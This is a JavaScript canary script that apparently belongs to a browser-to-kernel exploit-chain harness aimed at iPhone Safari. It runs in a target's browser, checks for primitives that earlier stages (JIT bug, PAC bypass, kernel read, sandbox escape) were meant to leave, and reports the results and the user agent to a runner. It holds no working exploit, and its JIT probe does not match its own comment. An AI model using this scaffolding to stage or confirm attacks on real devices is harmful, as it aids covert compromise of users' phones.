// stages/stage_canary.js — probes each stage of the chain from inside the
// target's browser and reports PASS/FAIL to the canary_matrix.py runner.
// Loaded after window.CANARY = {token, label}; the runner substitutes R() when
// this file does not carry it.
(function () {
  var C = window.CANARY || {};
  var T = C.token || "";
  function R(stage, ok, extra) {
    var url = "/r?t=" + encodeURIComponent(T) +
              "&stage=" + encodeURIComponent(stage) +
              "&ok=" + (ok ? 1 : 0) +
              "&x=" + encodeURIComponent(extra == null ? "" : String(extra));
    try { fetch(url, {keepalive: true}); } catch (e) {}
  }
  function attempt(fn) { try { return !!fn(); } catch (e) { return false; } }

  var probes = {
    // JSC: does a typed-array length mutation survive the current JIT?
    jsc: function () {
      var a = [1.1];
      a.push({});
      var o = {};
      var i = a.indexOf(o);
      if (i >= 0) a[i] = {};
      return typeof a[0] === "number";
    },
    // PAC: the interpose primitive installed by the dyld stage, if any.
    pac: function () { return !!window.__dyldOracle; },
    // WebGL/ANGLE reachable from the WebContent process.
    angle: function () {
      var gl = document.createElement("canvas").getContext("webgl2");
      return !!gl && gl.getParameter(gl.MAX_TEXTURE_SIZE) > 0;
    },
    // Kernel r/w stub left behind by the LPE stage.
    kern: function () { return typeof window.__kread64 === "function"; },
    // Sandbox extension primitive.
    sbx: function () { return typeof window.__sbxExt === "function"; },
    // MIG filter / remote call primitive.
    mig: function () { return typeof window.__remoteCall === "function"; }
  };

  R("start", true);
  Object.keys(probes).forEach(function (k) { R(k, attempt(probes[k])); });
  R("build", true, navigator.userAgent);
  var out = document.getElementById("o");
  if (out) out.textContent = "reported";
})();
